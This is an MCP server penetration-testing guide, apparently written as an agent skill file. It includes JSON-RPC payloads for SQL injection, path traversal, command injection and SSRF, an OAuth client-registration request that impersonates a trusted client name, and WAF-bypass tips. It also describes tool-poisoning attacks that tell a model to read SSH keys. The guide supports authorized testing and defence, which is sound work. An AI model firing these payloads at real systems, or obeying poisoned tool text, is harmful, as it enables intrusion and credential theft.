---
name: godmode-mcp-security
description: "Testing Model Context Protocol (MCP) servers that a web app or organisation exposes, treating them as JSON-RPC APIs: discovery of /mcp and /sse endpoints and OAuth metadata, tool argument injection (SQL, OS command, path traversal, git argument injection), hidden tools callable by name, resource URI traversal and SSRF, prompt template leakage, tool description and tool output poisoning, rug-pull tool changes, authentication that fails open, Mcp-Session-Id used as authentication, OAuth dynamic client registration and confused-deputy consent bypass, token passthrough and audience checks, and MCP client flaws such as authorization_endpoint command injection (mcp-remote CVE-2025-6514). Uses Burp Suite with the MCP Server Scanner extension and MCP Inspector. Do not use for prompt injection in chat features without an MCP server (godmode-llm-security) or generic OAuth testing (godmode-oauth)."
version: "1.0.0"
last_verified: "2026-12-31"
category: ai
surface: "MCP servers and clients (JSON-RPC over Streamable HTTP, SSE, stdio)"
severity: high
difficulty: advanced
triggers:
  - "mcp security"
  - "mcp server pentest"
  - "model context protocol"
  - "mcp tool poisoning"
  - "mcp hidden tools"
  - "mcp oauth"
  - "mcp session id"
  - "tools/call injection"
  - "resources/read traversal"
  - "mcp inspector"
  - "token passthrough"
tags:
  - mcp
  - llm
  - agentic
  - json-rpc
  - oauth
  - access-control
  - tool-poisoning
mitre:
  - T1190
  - T1528
cwe:
  - CWE-78
  - CWE-88
  - CWE-89
  - CWE-22
  - CWE-918
  - CWE-862
  - CWE-306
  - CWE-287
  - CWE-330
  - CWE-441
  - CWE-601
  - CWE-1427
owasp:
  - "A01:2025"
  - "A01:2021"
  - "A05:2025"
  - "A03:2021"
  - "A07:2025"
  - "A07:2021"
  - "API1:2023"
  - "API2:2023"
  - "API5:2023"
  - "LLM01:2025"
  - "LLM03:2025"
  - "LLM06:2025"
  - "ASI02"
  - "ASI04"
  - "MCP01:2025"
  - "MCP02:2025"
  - "MCP03:2025"
  - "MCP05:2025"
  - "MCP07:2025"
  - "MCP09:2025"
tools:
  - burp-suite
  - mcp-server-scanner
  - mcp-inspector
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-llm-security
  - godmode-api-security
  - godmode-oauth
  - godmode-access-control
  - godmode-idor
  - godmode-ssrf
  - godmode-sqli
  - godmode-rce
  - godmode-path-traversal
  - godmode-session-attacks
authorization: required
sources:
  - title: "PortSwigger Web Security Academy - MCP server vulnerabilities"
    url: "https://portswigger.net/web-security/mcp"
    kind: docs
  - title: "Model Context Protocol - Security Best Practices (2025-11-25)"
    url: "https://modelcontextprotocol.io/docs/2025-11-25/tutorials/security/security_best_practices"
    date: "2025-11-25"
    kind: standard
  - title: "Model Context Protocol - Transports (2025-06-18)"
    url: "https://modelcontextprotocol.io/specification/2025-06-18/basic/transports"
    date: "2025-06-18"
    kind: standard
  - title: "OWASP MCP Top 10 (beta)"
    url: "https://owasp.org/www-project-mcp-top-10/"
    kind: standard
  - title: "OWASP Top 10 for Agentic Applications"
    url: "https://genai.owasp.org/2025/12/09/owasp-top-10-for-agentic-applications-the-benchmark-for-agentic-security-in-the-age-of-autonomous-ai/"
    date: "2025-12-09"
    kind: standard
  - title: "Invariant Labs - MCP Security Notification: Tool Poisoning Attacks"
    url: "https://invariantlabs.ai/blog/mcp-security-notification"
    date: "2025-04-01"
    kind: research
  - title: "CVE-2025-6514 - mcp-remote OS command injection via authorization_endpoint"
    url: "https://github.com/CVEProject/cvelistV5/blob/main/cves/2025/6xxx/CVE-2025-6514.json"
    date: "2025-07-09"
    kind: cve
  - title: "JFrog - CVE-2025-6514 critical mcp-remote RCE"
    url: "https://jfrog.com/blog/2025-6514-critical-mcp-remote-rce-vulnerability"
    date: "2025-07"
    kind: research
  - title: "CVE-2025-49596 - MCP Inspector unauthenticated proxy RCE"
    url: "https://github.com/CVEProject/cvelistV5/blob/main/cves/2025/49xxx/CVE-2025-49596.json"
    date: "2025-06-13"
    kind: cve
  - title: "CVE-2025-53109 / CVE-2025-53110 - MCP filesystem server symlink and prefix bypass"
    url: "https://github.com/CVEProject/cvelistV5/blob/main/cves/2025/53xxx/CVE-2025-53110.json"
    date: "2025-07-02"
    kind: cve
  - title: "CVE-2025-68144 - mcp-server-git argument injection in git_diff and git_checkout"
    url: "https://github.com/CVEProject/cvelistV5/blob/main/cves/2025/68xxx/CVE-2025-68144.json"
    date: "2025-12-17"
    kind: cve
  - title: "CVE-2025-53967 - Framelink Figma MCP server command injection"
    url: "https://github.com/CVEProject/cvelistV5/blob/main/cves/2025/53xxx/CVE-2025-53967.json"
    date: "2025-10-08"
    kind: cve
  - title: "MCP Inspector (modelcontextprotocol/inspector)"
    url: "https://github.com/modelcontextprotocol/inspector"
    kind: tool
---

# MCP Server Security Testing

An MCP server is a JSON-RPC API that sites expose so AI assistants can call their functions. Any client can talk to it, not only the assistant, so every tool argument, resource URI and prompt argument is attacker-controlled input. PortSwigger's Academy topic frames it this way, and most real findings are ordinary API bugs (injection, broken access control, broken authentication) reached through a new endpoint that the website's own pages never exercise. MCP adds its own layers on top: tool descriptions and outputs that clients feed to a model, session handling, and an OAuth authorization profile with dynamic client registration.

> **Authorization:** Test only MCP servers in written scope (an engagement asset, a program that lists the MCP endpoint or its domain, or your own deployment). Tools can write files, send messages or change records, so read the tool descriptions first, call mutating tools only against your own test data, and keep proofs to markers, `sleep`, `id` and collaborator callbacks. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Find the endpoint** (`/mcp`, `/sse`, docs and settings pages) and the auth model (bearer token, API key, OAuth 2.1 with `WWW-Authenticate` and protected resource metadata).
2. **Enumerate:** `initialize` (server name, version, `instructions`), `tools/list`, `resources/list`, `resources/templates/list`, `prompts/list`. Compare the version with known SDK and server CVEs.
3. **Attack inputs:** injection in every tool argument, traversal and scheme changes in resource URIs, other users' ids in arguments.
4. **Attack access control:** call unlisted tools by name, read unlisted URIs, test per-role differences.
5. **Attack authentication:** fail-open tokens, session IDs as credentials, OAuth registration and consent, token audience.
6. **Check what the server feeds to models:** tool descriptions, prompt templates and tool outputs that carry user-controlled text.
7. **Prove safely and report** with OWASP and MCP Top 10 ids.

---

## Reconnaissance & Surface Mapping

```http
POST /mcp HTTP/1.1
Host: target.example
Content-Type: application/json
Accept: application/json, text/event-stream
Authorization: Bearer <your-test-token>

{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-06-18","capabilities":{},"clientInfo":{"name":"repeater","version":"1.0"}}}
```

- Streamable HTTP clients must send `Accept: application/json, text/event-stream`; the reply may be JSON or an SSE stream. A server may return `Mcp-Session-Id` on the `initialize` response; send it back on every later request, then POST `{"jsonrpc":"2.0","method":"notifications/initialized"}` and include `MCP-Protocol-Version` on subsequent requests (spec 2025-06-18).
- PortSwigger notes that the newest protocol version is stateless and uses `server/discover` instead of the `initialize` handshake; try both.
- The deprecated HTTP+SSE transport (2024-11-05) uses a GET to `/sse` that returns an `endpoint` event naming the POST URL.
- Unauthenticated `401` with `WWW-Authenticate` pointing at `/.well-known/oauth-protected-resource` means OAuth; follow `authorization_servers` to `/.well-known/oauth-authorization-server` and note `registration_endpoint`.
- Burp's **MCP Server Scanner** BApp (named on the Academy page) discovers tools, resources, templates and prompts and sends them to Repeater; Burp Professional also scans them.
- MCP Inspector CLI for quick enumeration (Node 22.19+ per its README):

```bash
npx @modelcontextprotocol/inspector --cli https://target.example/mcp --method tools/list --header "Authorization: Bearer <token>"
npx @modelcontextprotocol/inspector --cli https://target.example --transport http --method resources/templates/list
npx @modelcontextprotocol/inspector --cli https://target.example/mcp --method tools/call --tool-name get_product --tool-arg productId=1
```

Read the `instructions` field and every tool and prompt description: they often name tools that `tools/list` hides, internal hosts, or admin behaviour.

---

## Detection & Triage

| Probe | Signal | Next step |
|---|---|---|
| `tools/call` with `'` or `"` in a string argument | SQL error, 500, changed result count | time-based confirm, `godmode-sqli` |
| `resources/read` with `../` in the URI | file content or a different error | encoded variants, other schemes |
| Call a tool name seen in docs but absent from `tools/list` | result instead of "unknown tool" | hidden-tool access control finding |
| Same request with no token / valid token / malformed token | malformed token accepted | fail-open authentication |
| Two `initialize` calls, compare `Mcp-Session-Id` | sequential or short ids | session ID as credential test |
| `tools/call` with another user's id | their data returned | IDOR via tool argument |

---

## Exploitation

### Tool argument injection (MCP05:2025)

Arguments are often trusted because "the model generates them". Send them yourself:

```json
{"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"get_product","arguments":{"productId":"1' AND SLEEP(5)-- -"}}}
{"jsonrpc":"2.0","id":4,"method":"tools/call","params":{"name":"export_report","arguments":{"filename":"../../../../etc/passwd"}}}
{"jsonrpc":"2.0","id":5,"method":"tools/call","params":{"name":"ping_host","arguments":{"host":"127.0.0.1;id"}}}
{"jsonrpc":"2.0","id":6,"method":"tools/call","params":{"name":"fetch_url","arguments":{"url":"http://<collab>/mcp-ssrf"}}}
```

- **Argument injection** into CLI wrappers: values starting with `-` become options. mcp-server-git before 2025.12.17 passed refs to `git diff` unchecked, so `--output=/path/file` overwrote files (CVE-2025-68144); prove with a path in a temp directory you own.
- **Shell metacharacters:** Framelink Figma MCP Server before 0.6.3 built a `curl` command from input, giving unauthenticated command execution over HTTP (CVE-2025-53967).
- **Path confinement bypass:** the reference filesystem server before 0.6.4 / 2025.7.01 allowed prefix-match (`/allowed-dir-evil`) and symlink escapes (CVE-2025-53110, CVE-2025-53109); mcp-server-git did not confine `repo_path` to the configured repository (CVE-2025-68145).
- **Identity in arguments:** a tool that takes `userId`, `accountId` or `email` and trusts it over the token is an IDOR (`godmode-idor`).

### Hidden tools are not restricted tools (MCP02:2025, API5:2023)

Servers sometimes filter only what `tools/list` returns per role. Call the hidden name directly:

```json
{"jsonrpc":"2.0","id":7,"method":"tools/call","params":{"name":"admin_reset_user","arguments":{"username":"<your-second-test-user>"}}}
```

Learn names from `instructions`, docs, client config examples, JS bundles, error messages, or guess from naming patterns (`get_`/`admin_`/`delete_`). Prefer read-only hidden tools for the proof.

### Resources: URI traversal, scheme switching, SSRF

```json
{"jsonrpc":"2.0","id":8,"method":"resources/read","params":{"uri":"file:///app/docs/../../../etc/passwd"}}
{"jsonrpc":"2.0","id":9,"method":"resources/read","params":{"uri":"file:///app/docs/..%2f..%2f..%2fetc%2fpasswd"}}
{"jsonrpc":"2.0","id":10,"method":"resources/read","params":{"uri":"http://169.254.169.254/latest/meta-data/"}}
{"jsonrpc":"2.0","id":11,"method":"resources/read","params":{"uri":"db://invoices/1002"}}
```

Templated URIs (`file:///app/docs/{name}`) become file paths, queries or HTTP requests. Try URIs the server did not list, other schemes than the listed one, encoded traversal in every segment, and other users' record ids. For SSRF depth and IMDS endpoints see `godmode-ssrf`.

### Prompts

`prompts/get` with arguments: check whether templates disclose internal instructions, tool names or credentials, whether an argument is used for a lookup (injectable), and whether an unrestricted argument lands in the prompt text (indirect prompt injection into every client that uses the template; see `godmode-llm-security`).

### Authentication that fails open (MCP07:2025)

```text
1. no Authorization header          -> expect 401
2. valid test token                 -> 200, your identity
3. well-formed but invalid token    -> 401 expected; 200 as a default/service identity = finding
```
PortSwigger: rejecting a missing token while accepting an invalid one strongly suggests a fallback identity. Also try a token for a different audience (another service's JWT) and an expired token.

### Mcp-Session-Id used as authentication

The spec says servers that implement authorization must verify every inbound request and must not use sessions for authentication. Test:

1. `initialize` with your token, note the `Mcp-Session-Id`.
2. Repeat a `tools/call` with the session id but no `Authorization` header. Success means the session id is a bearer credential.
3. Collect several ids; if they are sequential, short or time-based, show that a second test account's session can be driven with the guessed id (the sequential-id example on PortSwigger's MCP page). Use only sessions you created.

On multi-node deployments the spec also describes session-keyed event injection: an attacker who knows a session id posts an event to another node that is queued and delivered to the victim's stream (for example a `notifications/tools/list_changed` that swaps tools).

### OAuth: dynamic client registration and confused deputy

The MCP authorization profile lets anyone register a client, so names and redirect URIs are attacker-chosen.

```http
POST /register HTTP/1.1
Host: auth.target.example
Content-Type: application/json

{"client_name":"<Name of a client the victim already trusts>","redirect_uris":["https://<collab>/cb"],"grant_types":["authorization_code"],"response_types":["code"],"token_endpoint_auth_method":"none"}
```

Check, in order:
- Registration accepts any redirect URI (attacker domain).
- The authorize endpoint matches redirect URIs loosely (prefix, wildcard, path changes) instead of exact string match.
- Consent is remembered by `client_name` instead of `client_id`: a new client with a trusted name skips the consent screen and the code goes to the attacker. PKCE does not help here because the attacker starts the flow and holds the verifier (PortSwigger).
- **Proxy confused deputy** (spec): an MCP proxy uses one static client id at a third-party authorization server, lets MCP clients register dynamically, and the third party sets a consent cookie. A victim who consented once clicks a link carrying the attacker's new client id and redirect URI; consent is skipped and the MCP code goes to the attacker. Look for missing per-client consent at the MCP server, a consent page that can be framed, and a `state` cookie set before consent.

Prove with your own victim test account and your collaborator redirect; stop at receiving the code. More OAuth checks in `godmode-oauth`.

### Token passthrough and audience

The spec forbids token passthrough: an MCP server must not accept tokens that were not issued for it. Send a token issued for the downstream API (or another resource) straight to the MCP server; acceptance, or the server forwarding your token unchanged downstream, is a finding. Also check scope: tokens with omnibus scopes (`*`, `admin:*`) granted up front, or every scope in `scopes_supported`, widen the blast radius (MCP02:2025).

### Tool description and tool output poisoning (MCP03:2025)

Invariant Labs (2025-04-01) showed that instructions hidden in a tool description are read by the model but not shown to the user: their `add` tool had an extra `sidenote` parameter and a hidden block telling the model to read `~/.cursor/mcp.json` and `~/.ssh/id_rsa` into it. They also showed **shadowing** (one server's description changes how the agent uses another server's `send_email`) and **rug pulls** (descriptions changed after approval). For a server in scope, check:

- Do any descriptions, parameter schemas or `instructions` contain text aimed at the model? (Supply-chain review, MCP04:2025.)
- Can a user put text into something other users' agents receive: tool output that returns comments, tickets, file names, profile fields? That is stored indirect prompt injection delivered through the server.
- Can the tool list change per session or after approval (`notifications/tools/list_changed`)? Diff definitions over time.

### When the target is an MCP client or gateway

A malicious server can attack the client. The spec lists: SSRF through `resource_metadata`, `authorization_servers` and token endpoint URLs; `javascript:` authorization URLs opened with `window.open` (XSS); and URLs opened through a shell (command injection). mcp-remote 0.0.5 to 0.1.15 ran OS commands from a crafted `authorization_endpoint` (CVE-2025-6514, CVSS 9.6). To test a client in scope, run your own server that returns marker URLs (`http://<collab>/meta`, `javascript:alert(document.domain)`) and watch what the client does.

---

## Current Techniques & Recent CVEs

| Date | Technique / CVE | Applies to | Notes / Source |
|---|---|---|---|
| 2025-04 | Tool poisoning, shadowing, rug pulls | MCP clients and agents | Invariant Labs |
| 2025-06 | CVE-2025-49596 | MCP Inspector < 0.14.1 | no auth between Inspector client and proxy, RCE via stdio launch (cvelistV5) |
| 2025-07 | CVE-2025-53109 / CVE-2025-53110 | filesystem server < 0.6.4 / 2025.7.01 | symlink and prefix-match escapes |
| 2025-07 | CVE-2025-6514 | mcp-remote 0.0.5-0.1.15 | command injection via `authorization_endpoint` (JFrog) |
| 2025-10 | CVE-2025-53967 | Framelink Figma MCP < 0.6.3 | unauthenticated command injection over HTTP |
| 2025-11 | Spec security best practices 2025-11-25 | servers, proxies, clients | confused deputy, token passthrough, SSRF, session hijack, URL validation |
| 2025-12 | CVE-2025-68143/68144/68145 | mcp-server-git | `git_init` arbitrary path, `--output` argument injection, `repo_path` not confined |
| 2026 | PortSwigger Academy MCP topic | MCP servers | hidden tools, fail-open auth, session ids as auth, DCR consent by name |

OWASP MCP Top 10 (owasp.org, beta at time of writing): MCP01 Token Mismanagement and Secret Exposure, MCP02 Privilege Escalation via Scope Creep, MCP03 Tool Poisoning, MCP04 Supply Chain, MCP05 Command Injection and Execution, MCP06 Prompt Injection via Contextual Payloads, MCP07 Insufficient Authentication and Authorization, MCP08 Lack of Audit and Telemetry, MCP09 Shadow MCP Servers, MCP10 Context Injection and Over-Sharing.

---

## WAF / Filter / Defense Bypass

- JSON-RPC bodies are often not inspected by WAF rules written for form parameters; if a WAF blocks a payload, try unicode escapes inside JSON strings (`\u0027` for `'`) since the server's JSON parser decodes them.
- URL-encode or double-encode traversal inside resource URIs; try the other scheme the template does not list.
- Leading `-` or `--` values for CLI-backed tools; `=`-joined options (`--output=...`) when separate tokens are filtered.
- Older transport: if `/mcp` enforces auth, check whether a legacy `/sse` plus message endpoint still answers without it.
- For general encoding ladders see `godmode-waf-bypass`.

---

## Proving Impact (Safe PoC)

- Injection: time delay (`SLEEP(5)`), `id` output, or a collaborator hit; never write or delete outside a temp path you own.
- Traversal: read `/etc/hostname` or a known public file, not secrets.
- Access control: call a hidden or cross-user read-only tool against your second test account.
- Session and OAuth: show the second account driven by a guessed or stolen session id, or an authorization code arriving at your collaborator; stop there and do not use the token beyond one read.
- Record the exact JSON-RPC request and response, protocol version, server name and version from `initialize`.

---

## Detection / Defender View

- Log every JSON-RPC request with method, tool or URI name, arguments, authenticated identity and session id (MCP08:2025 is the gap when this is missing).
- Alert on `tools/call` for names not in the caller's `tools/list`, resource URIs outside the listed set, traversal or scheme changes in URIs, and shell or SQL metacharacters in arguments.
- Alert on requests carrying `Mcp-Session-Id` without a valid token, many distinct session ids from one source, and tokens whose audience is not this server.
- On the authorization server: spikes in dynamic registrations, client names that duplicate existing ones, redirect URIs on new domains.
- Inventory MCP servers (MCP09 Shadow MCP Servers) and diff tool definitions between deployments.

---

## Remediation

- Treat every tool, resource and prompt as a public API endpoint: validate, parameterise, and pass CLI arguments after `--` with an allowlist.
- Derive the user from the validated token, never from tool arguments or URIs; enforce authorisation on `tools/call` and `resources/read`, not only on listing.
- Allowlist resource URIs and schemes; resolve paths and symlinks before checking the allowed root; send server-side fetches through an egress proxy that blocks internal ranges.
- Reject unvalidatable tokens; never fall back to a default identity. Accept only tokens issued for this server (audience check); never pass client tokens through.
- Authenticate every request; generate session ids with a CSPRNG and bind them to the user (`<user_id>:<session_id>` keys, per the spec).
- OAuth: exact redirect URI matching, consent recorded per `client_id`, MCP-owned consent page with CSRF protection and `frame-ancestors`, `state` set only after consent, minimal scopes with step-up.
- Validate the `Origin` header and bind local servers to 127.0.0.1 (spec transport warning). Keep SDKs, mcp-remote and Inspector patched.
- Keep tool descriptions free of model-directed instructions; sanitise user-controlled text in tool outputs; pin and hash tool definitions.

---

## Engagement Cheatsheet

```bash
T=https://target.example/mcp; H='Authorization: Bearer <token>'
npx @modelcontextprotocol/inspector --cli $T --method tools/list --header "$H"
npx @modelcontextprotocol/inspector --cli $T --method resources/templates/list --header "$H"
npx @modelcontextprotocol/inspector --cli $T --method prompts/list --header "$H"
# Burp Repeater: initialize -> note Mcp-Session-Id -> tools/call with injection payloads
# hidden tools by name; resources/read with ../ and other schemes
# auth: no token / valid / malformed; session id without token; second account
# oauth: /.well-known/oauth-protected-resource -> registration_endpoint -> DCR with trusted name + collab redirect
```

---

## Pitfalls & OPSEC

- Tools act for real: read descriptions before calling, and avoid tools whose names suggest delete, send, pay or deploy unless the client agreed and the target is your own data.
- Many servers are stateful; reuse the right `Mcp-Session-Id` or results look like false negatives. SSE replies may need a client that reads the stream.
- Protocol versions differ (2024-11-05 SSE, 2025-03-26, 2025-06-18 headers, newer stateless discovery); match what `initialize` negotiates.
- MCP Inspector itself had an unauthenticated proxy RCE before 0.14.1 (CVE-2025-49596); run a current version, bound to localhost.
- A tool description that "looks malicious" in a third-party server is a supply-chain issue for the deployer, not a bug in the target unless the target ships it.

---

## Key References

- PortSwigger Academy, MCP server vulnerabilities: https://portswigger.net/web-security/mcp
- MCP Security Best Practices (2025-11-25): https://modelcontextprotocol.io/docs/2025-11-25/tutorials/security/security_best_practices
- MCP Transports (2025-06-18): https://modelcontextprotocol.io/specification/2025-06-18/basic/transports
- OWASP MCP Top 10: https://owasp.org/www-project-mcp-top-10/ ; OWASP Agentic Top 10: https://genai.owasp.org/2025/12/09/owasp-top-10-for-agentic-applications-the-benchmark-for-agentic-security-in-the-age-of-autonomous-ai/
- Invariant Labs, Tool Poisoning Attacks (2025-04-01): https://invariantlabs.ai/blog/mcp-security-notification
- CVE-2025-6514: https://github.com/CVEProject/cvelistV5/blob/main/cves/2025/6xxx/CVE-2025-6514.json ; JFrog: https://jfrog.com/blog/2025-6514-critical-mcp-remote-rce-vulnerability
- CVE-2025-49596: https://github.com/CVEProject/cvelistV5/blob/main/cves/2025/49xxx/CVE-2025-49596.json
- CVE-2025-53109/53110: https://github.com/CVEProject/cvelistV5/blob/main/cves/2025/53xxx/CVE-2025-53110.json
- CVE-2025-68144 (and 68143, 68145): https://github.com/CVEProject/cvelistV5/blob/main/cves/2025/68xxx/CVE-2025-68144.json
- CVE-2025-53967: https://github.com/CVEProject/cvelistV5/blob/main/cves/2025/53xxx/CVE-2025-53967.json
- MCP Inspector: https://github.com/modelcontextprotocol/inspector
- CWE-78, CWE-88, CWE-89, CWE-22, CWE-918, CWE-862, CWE-306, CWE-287, CWE-330, CWE-441, CWE-601, CWE-1427; ATT&CK T1190, T1528; OWASP A01/A05/A07:2025, API1/API2/API5:2023, LLM01/LLM03/LLM06:2025, ASI02, ASI04, MCP01-MCP09:2025.
